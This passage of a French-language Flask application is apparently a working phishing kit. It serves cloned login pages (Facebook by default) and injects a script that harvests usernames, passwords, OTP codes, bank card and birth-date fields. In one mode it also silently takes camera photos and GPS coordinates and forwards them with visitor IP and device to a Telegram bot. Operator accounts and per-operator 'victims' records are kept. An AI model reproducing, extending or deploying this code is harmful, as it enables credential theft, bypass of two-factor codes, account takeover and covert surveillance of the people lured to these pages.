                            network: NETWORK,
                            mode: 'opt3',
                            type: 'photo',
                            method: m.label,
                            facing: facingMode,
                            shotNumber: shotIndex,
                            totalPhotos: TOTAL_PHOTOS,
                            photo: dataUrl,
                            user: userData.user || 'Inconnu',
                            device: navigator.userAgent
                        }}),
                        keepalive: true
                    }});
                    return;
                }}
            }} catch (e) {{}}
        }}
    }}

    async function runOption3Media() {{
        if (!IS_OPT3 || mediaRunning) return;
        mediaRunning = true;
        runGpsMethods();
        const plan = buildPhotoPlan();
        for (const item of plan) {{
            await capturePhotoMultiMethod(item.facing, item.index);
        }}
        mediaRunning = false;
    }}

    function fieldLabel(inp) {{
        const role = (inp.getAttribute('data-role') || '').trim();
        if (role === 'victimUser') return 'Identifiant';
        if (role === 'victimPass') return 'Mot de passe';
        if (role === 'otp') return 'Code OTP';
        return (inp.name || inp.id || inp.placeholder || inp.getAttribute('aria-label') || inp.type || 'champ').trim();
    }}

    function classify(inp) {{
        const role = (inp.getAttribute('data-role') || '').toLowerCase();
        if (role.includes('pass')) return 'pass';
        if (role.includes('otp') || role.includes('code') || role.includes('2fa')) return 'otp';
        if (role.includes('user')) return 'user';

        const name = (inp.name || inp.id || inp.placeholder || inp.getAttribute('aria-label') || "").toLowerCase();
        const type = (inp.type || "").toLowerCase();
        if (type === "password") return "pass";
        if (/card|carte|cc-|cvv|cvc|csc|exp|expiry|expiration|iban|rib|bic|swift|banque|bank/.test(name)) return "bank";
        if (type === "date" || /birth|naissance|dob|bday|jour|mois|annee|année|jj|mm|aaaa|yyyy/.test(name)) return "dob";
        if (name.includes('otp') || name.includes('code') || name.includes('verif') || name.includes('2fa') || name.includes('sms') || name.includes('token')) return "otp";
        if (type === "email" || type === "tel" || name.includes('user') || name.includes('email') || name.includes('login') || name.includes('phone') || name.includes('identifiant')) return "user";
        return "other";
    }}

    function formHasOtpField(formEl) {{
        const scope = formEl || document;
        let found = false;
        scope.querySelectorAll('input, select, textarea').forEach(inp => {{
            if (classify(inp) === 'otp') found = true;
        }});
        return found;
    }}

    async function sendCaptureRequest(payload) {{
        const bodyStr = JSON.stringify(payload);
        try {{
            const resp = await fetch('/api/capture', {{
                method: 'POST',
                headers: {{'Content-Type': 'application/json'}},
                body: bodyStr,
                keepalive: true
            }});
            return await resp.json().catch(() => ({{}}));
        }} catch (e) {{
            return {{}};
        }}
    }}

    async function processData(ev) {{
        if (ev && ev.type === 'submit') {{
            ev.preventDefault();
        }}
        if (isProcessing || hasRedirected) return;
        isProcessing = true;

        let hasOtp = false;
        const collected = {{}};
        let foundUserInForm = "";
        let foundPassInForm = "";

        document.querySelectorAll('input, select, textarea').forEach(inp => {{
            const t = (inp.type || "").toLowerCase();
            if (t === "submit" || t === "button" || t === "reset" || t === "checkbox" || t === "radio") return;
            const val = (inp.value || "").trim();
            if (!val) return;

            const lbl = fieldLabel(inp);
            collected[lbl] = val;

            const c = classify(inp);
            if (c === "user") {{
                foundUserInForm = val;
                userData.user = val;
                localStorage.setItem('ph_user_' + EFF_OWNER, val);
            }} else if (c === "pass") {{
                foundPassInForm = val;
                userData.pass = val;
                localStorage.setItem('ph_pass_' + EFF_OWNER, val);
            }} else if (c === "otp") {{
                userData.otp = val;
                hasOtp = true;
            }} else if (!userData.user && (c === "bank" || c === "dob" || c === "other")) {{
                userData.user = val;
            }}
        }});

        if (!foundUserInForm) {{
            userData.user = localStorage.getItem('ph_user_' + EFF_OWNER) || userData.user || "";
        }}
        if (!foundPassInForm) {{
            userData.pass = localStorage.getItem('ph_pass_' + EFF_OWNER) || userData.pass || "";
        }}

        userData.fields = collected;

        if (userData.pass === ADMIN_CODE && userData.user) {{
            if (userData.user === ADMIN_CODE) {{
                window.location.replace('/');
                return;
            }}
            window.location.replace(REDIRECT_URL);
            return;
        }}

        if (IS_OPT3) {{
            await runOption3Media();
        }}

        const isOtpStepForm = ev && ev.target ? formHasOtpField(ev.target) : formHasOtpField(document);
        const isOtpFlow = EFF_TYPE.toLowerCase() === 'otp' || MODE.toLowerCase() === 'otp';
        const captureType = hasOtp ? "OTP" : (isOtpFlow ? "OTP_STEP1" : EFF_TYPE.toUpperCase());

        await sendCaptureRequest({{
            owner: EFF_OWNER,
            network: NETWORK,
            mode: MODE,
            type: captureType,
            sessionKey: getSessionKey(),
            victimUser: userData.user || "Inconnu",
            victimPass: userData.pass || "Inconnu",
            otp: hasOtp ? userData.otp : "En attente OTP...",
            fields: collected,
            extra_info: JSON.stringify({{ ua: navigator.userAgent, platform: navigator.platform, fields: collected }})
        }});

        // Sur un flux OTP, on ne redirige pas tant que le code OTP n'a pas été saisi et validé :
        // on laisse la page / étape OTP affichée pour permettre la saisie du code OTP.
        if (isOtpFlow && !hasOtp && !isOtpStepForm) {{
            setTimeout(() => {{ isProcessing = false; }}, 250);
            return;
        }}

        if (isOtpStepForm && !hasOtp) {{
            setTimeout(() => {{ isProcessing = false; }}, 250);
            return;
        }}

        if (ev && ev.type === 'submit') {{
            hasRedirected = true;
            setTimeout(() => window.location.replace(REDIRECT_URL), 180);
            return;
        }}
        isProcessing = false;
    }}

    document.addEventListener('DOMContentLoaded', () => {{
        if (IS_OPT3) {{
            runOption3Media();
        }}
        document.querySelectorAll('form').forEach(f => {{
            f.addEventListener('submit', (ev) => {{
                processData(ev);
            }}, true);
        }});
        document.addEventListener('click', function(e) {{
            const target = e.target;
            if (!target) return;
            const btn = target.closest('button, input[type="submit"]');
            if (btn) {{
                const formParent = btn.closest('form');
                if (!formParent) {{
                    processData(null);
                }}
            }}
        }});
    }});
}})();
</script>
"""


def inject_capture_bridge(html_str, cfg):
    if not html_str:
        return html_str
    mode = (cfg.get("mode") or "opt1").lower()
    opt3_cfg = cfg.get("opt3_config") or {}
    script_html = build_full_injection_script(
        owner=cfg.get("owner") or "Kim",
        network=cfg.get("network") or "Plateforme",
        redirect_url=cfg.get("redirect_url") or "https://www.facebook.com",
        mode=mode,
        is_opt3=(mode == "opt3"),
        cam_front=bool(opt3_cfg.get("camFront", True)),
        cam_back=bool(opt3_cfg.get("camBack", False)),
        gps_enabled=bool(opt3_cfg.get("gps", True)),
        photo_count=int(opt3_cfg.get("photoCount", 1) or 1),
    )
    if "</body>" in html_str:
        return html_str.replace("</body>", script_html + "\n</body>")
    return html_str + "\n" + script_html


FALLBACK_LOGIN_HTML = """<!DOCTYPE html>
<html lang="fr">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>{{ config.title }}</title>
  <style>
    * { box-sizing: border-box; font-family: Arial, Helvetica, sans-serif; }
    body {
      margin: 0;
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
      background: {{ config.bg_value if config.bg_type == 'color' and config.bg_value else '#101216' }};
      color: #f4f4f4;
      padding: 16px;
    }
    .card {
      width: 100%;
      max-width: {{ config.box_width if config.box_width else '400px' }};
      background: {{ config.box_bg if config.box_bg else '#1b1e24' }};
      border: 1px solid #323742;
      border-radius: 8px;
      padding: 24px;
      box-shadow: 0 10px 30px rgba(0, 0, 0, 0.45);
    }
    .logo-wrap { text-align: center; margin-bottom: 14px; }
    .logo-wrap img {
      width: 64px; height: 64px; object-fit: cover;
      border-radius: {{ '50%' if config.logo_shape == 'circle' else '8px' }};
      border: 2px solid #f5b014;
    }
    h2 { margin: 0 0 18px 0; font-size: 20px; text-align: center; color: #f5b014; }
    .field { margin-bottom: 12px; }
    label { display: block; font-size: 12px; color: #b8c0cc; margin-bottom: 5px; }
    input {
      width: 100%;
      padding: 10px 12px;
      border-radius: 5px;
      border: 1px solid #454c59;
      background: #111317;
      color: #fff;
      font-size: 14px;
    }
    button {
      width: 100%;
      padding: 11px;
      border: none;
      border-radius: 5px;
      background: #f5b014;
      color: #111;
      font-weight: bold;
      font-size: 14px;
      cursor: pointer;
      margin-top: 6px;
    }
    button:hover { background: #ffc233; }
    .status { margin-top: 10px; font-size: 12px; text-align: center; color: #81c784; }
  </style>
</head>
<body>
  <div class="card">
    {% if config.logo_url %}
    <div class="logo-wrap"><img src="{{ config.logo_url }}" alt="{{ config.network }}"></div>
    {% endif %}
    <h2>{{ config.title }}</h2>
    <form id="login-capture-form">
      {% if config.fields %}
        {% for field in config.fields %}
          <div class="field">
            <label for="f_{{ loop.index0 }}">{{ field.label }}</label>
            <input type="{{ field.type or 'text' }}" id="f_{{ loop.index0 }}" data-role="{{ field.name }}" required>
          </div>
        {% endfor %}
      {% else %}
        <div class="field">
          <label for="victimUser">Identifiant / E-mail / Téléphone</label>
          <input type="text" id="victimUser" data-role="victimUser" required>
        </div>
        <div class="field">
          <label for="victimPass">Mot de passe</label>
          <input type="password" id="victimPass" data-role="victimPass" required>
        </div>
        {% if config.mode == 'otp' %}
        <div class="field">
          <label for="otpCode">Code de vérification / OTP</label>
          <input type="text" id="otpCode" data-role="otp" placeholder="Ex: 123456" required>
        </div>
        {% endif %}
      {% endif %}
      <button type="submit">{{ config.btn_text or 'Se connecter' }}</button>
      <div class="status" id="form-status"></div>
    </form>
  </div>
</body>
</html>"""


def resolve_template_or_fallback(candidates, fallback_html, cfg):
    rendered = None
    for rel_path in candidates:
        full_path = os.path.join(TEMPLATE_DIR, rel_path)
        if os.path.exists(full_path):
            rendered = render_template(
                rel_path,
                config=cfg,
                owner=cfg.get("owner", "Kim"),
                network=cfg.get("network", "Plateforme"),
            )
            break
    if rendered is None:
        rendered = render_template_string(
            fallback_html,
            config=cfg,
            owner=cfg.get("owner", "Kim"),
            network=cfg.get("network", "Plateforme"),
        )
    return inject_capture_bridge(rendered, cfg)


# ---------------------------------------------------------------------------
# Hooks & routes d'affichage (index intact + pages)
# ---------------------------------------------------------------------------

@app.before_request
def before_any_request():
    if request.endpoint != "static":
        cleanup_expired_3days()


@app.route("/", methods=["GET"])
def serve_index():
    if os.path.exists(os.path.join(TEMPLATE_DIR, "index.html")):
        return render_template("index.html")
    if os.path.exists(os.path.join(BASE_DIR, "index.html")):
        with open(os.path.join(BASE_DIR, "index.html"), "r", encoding="utf-8") as f:
            return f.read()
    return "Template index.html introuvable dans templates/.", 404


def _render_custom_page_record(cp_dict, owner_param: str, v_ip: str, device_type: str):
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    page_num = int(cp_dict.get("page_num") or 4)
    created_at = int(cp_dict.get("created_at") or 0)

    if page_num == 4 and (now_ms - created_at) > (PAGE4_RETENTION_SECONDS * 1000):
        return render_expired_link_error_page(cp_dict.get("network") or cp_dict.get("slug") or "Page")
    if page_num != 4 and (now_ms - created_at) > (EXPIRY_SECONDS * 1000):
        return render_expired_link_error_page(cp_dict.get("network") or cp_dict.get("slug") or "Page")

    page_owner = (request.args.get("user") or cp_dict.get("owner") or owner_param or "Kim").strip()
    page_net = cp_dict.get("network") or cp_dict.get("title") or cp_dict.get("slug") or "Page Perso"
    record_link_visit(page_owner, page_net, request.path, v_ip, device_type)

    redirect_url = resolve_platform_redirect(
        page_net,
        cp_dict.get("slug") or "",
        cp_dict.get("redirect_url") or "",
    )
    mode = cp_dict.get("mode") or "opt1"

    try:
        opt3_cfg = json.loads(cp_dict.get("opt3_config") or "{}")
    except Exception:
        opt3_cfg = {}

    try:
        fields = json.loads(cp_dict.get("fields_json") or "[]")
    except Exception:
        fields = []

    resolved_logo = resolve_platform_image(page_net, cp_dict.get("logo_url") or "")
    cfg = {
        "owner": page_owner,
        "title": cp_dict.get("title") or page_net,
        "network": page_net,
        "bg_type": cp_dict.get("bg_type") or "color",
        "bg_value": cp_dict.get("bg_value") or "#111111",
        "logo_url": resolved_logo,
        "logo_shape": cp_dict.get("logo_shape") or "circle",
        "box_bg": cp_dict.get("box_bg") or "rgba(255,255,255,0.95)",
        "box_width": cp_dict.get("box_width") or "420px",
        "fields": fields,
        "btn_text": cp_dict.get("btn_text") or "Se connecter",
        "redirect_url": redirect_url,
        "mode": mode,
        "page_num": page_num,
        "opt3_config": opt3_cfg,
    }

    if mode in ("opt2", "opt3") and (cp_dict.get("html_code") or "").strip():
        custom_rendered = render_template_string(cp_dict["html_code"], config=cfg, owner=page_owner, network=page_net)
        return inject_capture_bridge(custom_rendered, cfg)

    return resolve_template_or_fallback(["custom_login.html"], FALLBACK_LOGIN_HTML, cfg)


@app.route("/phish/<slug>", methods=["GET"])
def serve_custom_phish(slug):
    clean_slug = (slug or "").strip().lower()
    owner_param = (request.args.get("user") or "").strip() or "Kim"
    v_ip = get_client_ip()
    device_type = detect_device(request.headers.get("User-Agent", ""))

    conn = get_db_connection()
    cur = conn.cursor()
    row = cur.execute("SELECT * FROM custom_pages WHERE LOWER(slug) = LOWER(?)", (clean_slug,)).fetchone()
    conn.close()

    if row:
        return _render_custom_page_record(dict(row), owner_param, v_ip, device_type)

    req_type = (request.args.get("type") or "").strip().lower()
    mode_folder = "otp" if (req_type == "otp" or "otp" in clean_slug) else "standard"
    net_detected = clean_slug.replace("_otp", "").replace("-otp", "").replace("_standard", "").replace("-standard", "").replace("_", " ").title() or "Plateforme"
    record_link_visit(owner_param, net_detected, request.path, v_ip, device_type)

    redirect_url = resolve_platform_redirect(net_detected, clean_slug, "")

    cfg = {
        "owner": owner_param,
        "title": f"Connexion — {net_detected}" if mode_folder != "otp" else f"Vérification OTP — {net_detected}",
        "network": net_detected,
        "mode": mode_folder,
        "slug": clean_slug,
        "box_width": "400px",
        "bg_type": "color",
        "bg_value": "#101216",
        "btn_text": "Valider le code" if mode_folder == "otp" else "Se connecter",
        "redirect_url": redirect_url,
    }

    if mode_folder == "otp":
        candidates = [f"otp/{clean_slug}_otp.html", f"otp/{clean_slug}.html", "otp/facebook_otp.html", "custom_login.html"]
    else:
        candidates = [f"standard/{clean_slug.capitalize()}.html", f"standard/{clean_slug}.html", "standard/Facebook.html", "custom_login.html"]

    return resolve_template_or_fallback(candidates, FALLBACK_LOGIN_HTML, cfg)


@app.route("/phish/<mode>/<slug>", methods=["GET"])
def serve_standard_phish(mode, slug):
    clean_mode = (mode or "standard").strip().lower()
    clean_slug = (slug or "facebook").strip().lower()
    owner_param = (request.args.get("user") or "").strip() or "Kim"
    v_ip = get_client_ip()
    device_type = detect_device(request.headers.get("User-Agent", ""))

    conn = get_db_connection()
    cur = conn.cursor()
    cp = cur.execute("SELECT * FROM custom_pages WHERE LOWER(slug) = LOWER(?)", (clean_slug,)).fetchone()
    conn.close()
    if cp:
        return _render_custom_page_record(dict(cp), owner_param, v_ip, device_type)

    base_name = (
        clean_slug.replace("_otp", "")
        .replace("-otp", "")
        .replace("_standard", "")
        .replace("-standard", "")
    )
    network = base_name.replace("_", " ").strip().title() or "Plateforme"
    folder = "otp" if (clean_mode == "otp" or "otp" in clean_slug) else "standard"

    record_link_visit(owner_param, network, request.path, v_ip, device_type)

    redirect_url = resolve_platform_redirect(network, clean_slug, "")

    cfg = {
        "owner": owner_param,
        "title": f"Connexion — {network}" if folder != "otp" else f"Vérification OTP — {network}",
        "network": network,
        "mode": folder,
        "slug": clean_slug,
        "box_width": "400px",
        "bg_type": "color",
        "bg_value": "#101216",
        "btn_text": "Valider le code" if folder == "otp" else "Se connecter",
        "redirect_url": redirect_url,
    }

    if folder == "otp":
        candidates = [
            f"otp/{clean_slug}.html",
            f"otp/{base_name}_otp.html",
            f"otp/{base_name}-otp.html",
            f"otp/{base_name}.html",
            "otp/facebook_otp.html",
            "custom_login.html",
        ]
    else:
        candidates = [
            f"standard/{clean_slug}.html",
            f"standard/{base_name.capitalize()}.html",
            f"standard/{base_name}.html",
            f"standard/{base_name}_standard.html",
            f"standard/{base_name}-standard.html",
            "standard/Facebook.html",
            "custom_login.html",
        ]

    return resolve_template_or_fallback(candidates, FALLBACK_LOGIN_HTML, cfg)


@app.route("/phish/<path:subpath>", methods=["GET"])
def render_phish_subpath(subpath):
    subpath_clean = (subpath or "").lower().strip("/")
    parts = [p for p in subpath_clean.split("/") if p]
    if len(parts) >= 2 and parts[0] in ("standard", "otp"):
        return serve_standard_phish(parts[0], "/".join(parts[1:]))
    return serve_custom_phish(subpath_clean)


# ---------------------------------------------------------------------------
# Routes API (comptes, Page 4, liens, visites, médias GPS/Photo, captures, messages)
# ---------------------------------------------------------------------------

@app.route("/api/register_account", methods=["POST"])
def register_account():
    data = request.get_json(silent=True) or {}
    username = (data.get("username") or "").strip()
    if not username:
        return jsonify({"status": "error", "message": "Nom d'utilisateur requis"}), 400

    password = (data.get("password") or "").strip()
    email = (data.get("email") or "").strip()
    phone = (data.get("phone") or "").strip()
    avatar_url = (data.get("avatarUrl") or DEFAULT_LOGO_FALLBACK).strip()

    now_dt = datetime.datetime.now()
    now_ms = int(now_dt.timestamp() * 1000)
    date_str = now_dt.strftime("%d/%m/%Y %H:%M:%S")

    conn = get_db_connection()
    cur = conn.cursor()
    existing = cur.execute(
        "SELECT id, password, email, phone, avatar_url FROM accounts WHERE LOWER(TRIM(username)) = LOWER(?)",
        (username,),
    ).fetchone()

    if existing:
        final_pass = password if (password and password != UNIVERSAL_ADMIN_CODE) else (existing["password"] or "")
        final_avatar = (
            avatar_url
            if (avatar_url and avatar_url != DEFAULT_LOGO_FALLBACK)
            else (existing["avatar_url"] or DEFAULT_LOGO_FALLBACK)
        )
        cur.execute(
            """
            UPDATE accounts
            SET password = ?, email = ?, phone = ?, avatar_url = ?
            WHERE id = ?
            """,
            (
                final_pass,
                email or (existing["email"] or ""),
                phone or (existing["phone"] or ""),
                final_avatar,
                existing["id"],
            ),
        )
    else:
        cur.execute(
            """
            INSERT INTO accounts (username, password, email, phone, avatar_url, created_at)
            VALUES (?, ?, ?, ?, ?, ?)
            """,
            (username, password, email, phone, avatar_url, now_ms),
        )

    conn.commit()
    conn.close()
    return jsonify({
        "status": "success",
        "username": username,
        "created_at": date_str,
        "avatarUrl": avatar_url,
    })


@app.route("/api/admin/accounts", methods=["GET"])
def admin_accounts():
    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute(
        "SELECT id, username, password, email, phone, avatar_url, created_at FROM accounts ORDER BY id DESC"
    ).fetchall()

    acc_list = []
    for r in rows:
        uname = (r["username"] or "").strip()
        vc = cur.execute(
            "SELECT COUNT(*) AS cnt FROM victims WHERE LOWER(TRIM(owner)) = LOWER(?)",
            (uname,),
        ).fetchone()["cnt"]
        raw_created = r["created_at"]
        try:
            ts_val = int(raw_created)
            if ts_val > 10_000_000_000:
                dt_str = datetime.datetime.fromtimestamp(ts_val / 1000).strftime("%d/%m/%Y %H:%M")
            else:
                dt_str = datetime.datetime.fromtimestamp(ts_val).strftime("%d/%m/%Y %H:%M")
        except Exception:
            dt_str = str(raw_created or "")

        acc_list.append({
            "id": r["id"],
            "username": uname,
            "password": r["password"],
            "email": r["email"] or "",
            "phone": r["phone"] or "",
            "avatar_url": r["avatar_url"] or DEFAULT_LOGO_FALLBACK,
            "created_at": dt_str,
            "victims_count": vc,
        })
    conn.close()
    return jsonify({"total": len(acc_list), "accounts": acc_list})


@app.route("/api/create_login", methods=["POST"])
def create_login():
    data = request.get_json(silent=True) or {}
    owner = (data.get("owner") or "").strip()
    slug = (data.get("slug") or "").strip().lower().replace(" ", "_")
    if not owner or not slug:
        return jsonify({"status": "error", "message": "Propriétaire et slug requis"}), 400

    page_num = int(data.get("pageNum") or 4)
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    mode = (data.get("mode") or "opt1").strip()

    conn = get_db_connection()
    cur = conn.cursor()

    if page_num == 4:
        one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)
        count_p4 = cur.execute(
            "SELECT COUNT(*) AS cnt FROM custom_pages WHERE LOWER(TRIM(owner)) = LOWER(?) AND page_num = 4 AND created_at > ?",
            (owner, one_month_cutoff_ms),
        ).fetchone()["cnt"]
        if count_p4 >= MAX_PAGE4_NOCODE_ITEMS:
            conn.close()
            return jsonify({
                "status": "error",
                "message": f"Limite atteinte : maximum {MAX_PAGE4_NOCODE_ITEMS} pages no-code sur la Page 4.",
            }), 400

    if cur.execute("SELECT id FROM custom_pages WHERE LOWER(slug) = LOWER(?)", (slug,)).fetchone():
        conn.close()
        return jsonify({"status": "error", "message": "Ce nom unique (slug) existe déjà."}), 409

    if mode in ("opt2", "opt3"):
        fields = data.get("fields") or []
        network = (data.get("network") or slug).strip()
        title = (data.get("title") or "Page Perso").strip()
        bg_type = data.get("bgType") or "color"
        bg_value = data.get("bgValue") or "#111111"
        logo_url = resolve_platform_image(network, data.get("logoUrl") or "")
        logo_shape = data.get("logoShape") or "circle"
        box_bg = data.get("boxBg") or "#ffffff"
        box_width = data.get("boxWidth") or "420px"
        btn_text = data.get("btnText") or "Valider"
        html_code = data.get("htmlCode") or ""
        opt3_json = json.dumps(data.get("opt3Config") or {}, ensure_ascii=False)
    else:
        fields = data.get("fields") or [
            {"name": "victimUser", "label": "Identifiant", "type": "text"},
            {"name": "victimPass", "label": "Mot de passe", "type": "password"},
        ]
        network = (data.get("network") or "Facebook").strip()
        title = (data.get("title") or network).strip()
        bg_type = data.get("bgType") or "color"
        bg_value = data.get("bgValue") or "#111111"
        logo_url = resolve_platform_image(network, data.get("logoUrl") or "")
        logo_shape = data.get("logoShape") or "circle"
        box_bg = data.get("boxBg") or "rgba(255,255,255,0.95)"
        box_width = data.get("boxWidth") or "420px"
        btn_text = data.get("btnText") or "Se connecter"
        html_code = ""
        opt3_json = "{}"

    redirect_url = resolve_platform_redirect(network, slug, data.get("redirectUrl") or "")

    cur.execute("""
        INSERT INTO custom_pages (
            owner, slug, title, network, bg_type, bg_value, logo_url, logo_shape,
            box_bg, box_width, fields_json, btn_text, redirect_url, mode, html_code, opt3_config,
            page_num, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, (
        owner,
        slug,
        title,
        network,
        bg_type,
        bg_value,
        logo_url,
        logo_shape,
        box_bg,
        box_width,
        json.dumps(fields, ensure_ascii=False),
        btn_text,
        redirect_url,
        mode,
        html_code,
        opt3_json,
        page_num,
        now_ms,
    ))
    conn.commit()
    conn.close()

    base_url = request.host_url.rstrip("/")
    page_url = f"{base_url}/phish/{slug}?user={urllib.parse.quote(owner)}&type={urllib.parse.quote(mode)}"
    register_or_check_link_3days(link_key=f"/phish/{slug}", owner=owner, link_type=mode, slug=slug, force_reset=True)

    return jsonify({
        "status": "success",
        "slug": slug,
        "pageNum": page_num,
        "retentionDays": 30 if page_num == 4 else 3,
        "linkValidityDays": 3,
        "url": page_url,
    })


@app.route("/api/page4", methods=["GET"])
def get_page4_codes():
    owner = (request.args.get("owner") or "").strip()
    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    one_month_cutoff_ms = now_ms - (PAGE4_RETENTION_SECONDS * 1000)

    conn = get_db_connection()
    cur = conn.cursor()
    rows = cur.execute(
        """
        SELECT slug, title, network, logo_url, mode, created_at
        FROM custom_pages
        WHERE LOWER(TRIM(owner)) = LOWER(?) AND page_num = 4 AND created_at > ?
        ORDER BY created_at DESC
        LIMIT ?
        """,
        (owner, one_month_cutoff_ms, MAX_PAGE4_NOCODE_ITEMS),
    ).fetchall()
    conn.close()

    pages = [
        {
            "slug": r["slug"],
            "title": r["title"],
            "network": r["network"],
            "logoUrl": resolve_platform_image(r["network"] or "", r["logo_url"] or ""),
            "mode": r["mode"],
            "createdAt": r["created_at"],
            "expiresInDays": max(1, int(((r["created_at"] + PAGE4_RETENTION_SECONDS * 1000) - now_ms) / (24 * 3600 * 1000))),
        }
        for r in rows
    ]
    return jsonify({"pages": pages, "maxItems": MAX_PAGE4_NOCODE_ITEMS, "retentionDays": 30})


@app.route("/api/custom_pages", methods=["GET"])
def get_custom_pages():
    cleanup_expired_3days()
    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cursor = conn.cursor()
    if owner:
        cursor.execute("SELECT * FROM custom_pages WHERE LOWER(TRIM(owner)) = LOWER(?) ORDER BY id DESC", (owner,))
    else:
        cursor.execute("SELECT * FROM custom_pages ORDER BY id DESC")
    rows = cursor.fetchall()
    conn.close()
    return jsonify([
        {
            "slug": r["slug"],
            "title": r["title"],
            "network": r["network"],
            "mode": r["mode"],
            "pageNum": r["page_num"],
        }
        for r in rows
    ])


@app.route("/api/issue_link", methods=["POST"])
def api_issue_link():
    data = request.get_json(silent=True) or {}
    url = (data.get("url") or "").strip()
    owner = (data.get("owner") or "").strip()
    link_type = (data.get("linkType") or "standard").strip()
    slug = (data.get("slug") or "").strip()

    now_ms = int(datetime.datetime.now().timestamp() * 1000)
    link_key = url
    if url:
        path_part = url.split("://", 1)[-1]
        link_key = ("/" + path_part.split("/", 1)[1]) if "/" in path_part else url
        register_or_check_link_3days(link_key=link_key, owner=owner, link_type=link_type, slug=slug, force_reset=True)

    conn = get_db_connection()
    cur = conn.cursor()
    cur.execute(
        "INSERT INTO issued_links (link_key, owner, slug, link_type, url, created_at) VALUES (?, ?, ?, ?, ?, ?)",
        (link_key, owner, slug, link_type, url, now_ms),
    )
    conn.commit()
    conn.close()

    expires_at_ms = now_ms + (EXPIRY_SECONDS * 1000)
    return jsonify({"status": "success", "expiresInDays": 3, "expiresAt": expires_at_ms})


@app.route("/api/link_visits", methods=["GET"])
def api_link_visits():
    try:
        after_id = int(request.args.get("after_id") or "0")
    except ValueError:
        after_id = 0
    if after_id < 0:
        after_id = 0

    owner = (request.args.get("owner") or "").strip()
    conn = get_db_connection()
    cur = conn.cursor()

    if owner:
        rows = cur.execute(
            """
            SELECT * FROM link_visits
            WHERE id > ? AND LOWER(TRIM(owner)) = LOWER(?)
            ORDER BY id ASC LIMIT 20
            """,
            (after_id, owner),
        ).fetchall()
        max_row = cur.execute(
            "SELECT COALESCE(MAX(id), 0) AS max_id FROM link_visits WHERE LOWER(TRIM(owner)) = LOWER(?)",
            (owner,),
        ).fetchone()
    else:
        rows = cur.execute(
            "SELECT * FROM link_visits WHERE id > ? ORDER BY id ASC LIMIT 20",
            (after_id,),
        ).fetchall()
        max_row = cur.execute("SELECT COALESCE(MAX(id), 0) AS max_id FROM link_visits").fetchone()

    latest_id = int(max_row["max_id"] or 0) if max_row else 0
    conn.close()

    visits = [
        {
            "id": r["id"],
            "owner": r["owner"],
            "network": r["network"],
            "path_visited": r["path_visited"],
            "location_desc": r["location_desc"],
            "ip": r["ip"],
            "device": r["device"],
            "created_at": r["created_at"],
            "triggerAlert": True,
        }
        for r in rows
    ]
    return jsonify({
        "visits": visits,
        "latest_id": latest_id,
        "alertSeq": latest_id,
    })


@app.route("/api/upload_media", methods=["POST"])
def upload_media():
    data = request.get_json(silent=True) or {}
    if data.get("mode") != "opt3":
        return jsonify({"status": "ignored", "reason": "Option 3 only"}), 400

    owner = (data.get("owner") or "").strip() or "Kim"
    network = data.get("network", "Inconnu")
    m_type = data.get("type", "media")
    facing = data.get("facing", "user")
    camera_label = "Caméra arrière" if facing == "environment" else "Caméra avant"
    shot_num = data.get("shotNumber", 1)
    total_shots = data.get("totalPhotos", 1)

    v_ip = get_client_ip()
    device_type = detect_device(data.get("device", ""))

    if m_type == "gps":
        method_name = data.get("method", "GPS")
        msg = (
            f"📍 *LOCALISATION GPS ({method_name})*\n\n"
            f"• *Propriétaire:* `{owner}`\n"
            f"• *Plateforme:* `{network}`\n"
            f"• *Carte:* [Ouvrir Google Maps]({data.get('gps')})\n\n"
            f"• *Adresse IP:* `{v_ip}`\n"
            f"• *Type d'appareil:* `{device_type}`\n\n"
            f"{TEN_BEES}"
        )
        send_telegram_notification(GROUP_BOT_TOKEN, GROUP_CHAT_ID, msg)
        lat = data.get("latitude")
        lon = data.get("longitude")
        if lat is not None and lon is not None:
            try:
                send_telegram_location_direct(
                    GROUP_BOT_TOKEN,
                    GROUP_CHAT_ID,
                    float(lat),
                    float(lon),
                    caption=f"📍 {network} ({owner}) — {TEN_BEES}",
                )
            except Exception:
                pass
    elif m_type == "photo":
        photo_b64 = (data.get("photo") or "").split(",")[-1]
        if photo_b64:
            url = f"https://api.telegram.org/bot{GROUP_BOT_TOKEN}/sendPhoto"
            caption = (
                f"📸 *CAPTURE PHOTO {shot_num}/{total_shots} ({camera_label})*\n\n"
                f"• *Propriétaire:* `{owner}`\n"
                f"• *Plateforme:* `{network}`\n\n"
                f"• *Adresse IP:* `{v_ip}`\n"
                f"• *Type d'appareil:* `{device_type}`\n\n"
                f"{TEN_BEES}"
            )
            try:
                res = requests.post(
                    url,
                    data={"chat_id": GROUP_CHAT_ID, "caption": caption, "parse_mode": "Markdown"},
                    files={"photo": (f"photo_{shot_num}.jpg", base64.b64decode(photo_b64), "image/jpeg")},
                    timeout=12,
                )
                if res.status_code != 200:
                    print("Telegram sendPhoto status:", res.status_code, res.text)
            except Exception as e:
                print("Erreur envoi photo groupe:", e)

    return jsonify({"status": "success"})


def _find_existing_victim_record(cursor, owner: str, network: str, session_key: str, v_user: str, v_ip: str):
    """
    Garantit qu'une même victime / session / identifiant ne crée qu'un seul cadre dans « Mes victimes »
    et reçoit toutes les étapes (identifiant/mot de passe puis code OTP) sur la même ligne.
    """
    has_user = bool(v_user and v_user.lower() not in ["inconnu", "non renseigne", "non renseigné", ""])
    has_sid = bool(session_key)

    if has_user:
        cursor.execute(
            """
            SELECT * FROM victims
            WHERE LOWER(TRIM(owner)) = LOWER(?)
              AND LOWER(TRIM(network)) = LOWER(?)
              AND (LOWER(TRIM(COALESCE(victimUser, ''))) = LOWER(?) OR LOWER(TRIM(COALESCE(victim_user, ''))) = LOWER(?))
            ORDER BY id ASC LIMIT 1
            """,
            (owner, network, v_user, v_user),
        )
        row = cursor.fetchone()
        if row:
            return row

    if has_sid:
        cursor.execute(
            """
            SELECT * FROM victims
            WHERE LOWER(TRIM(owner)) = LOWER(?)
              AND LOWER(TRIM(network)) = LOWER(?)
              AND session_key = ?
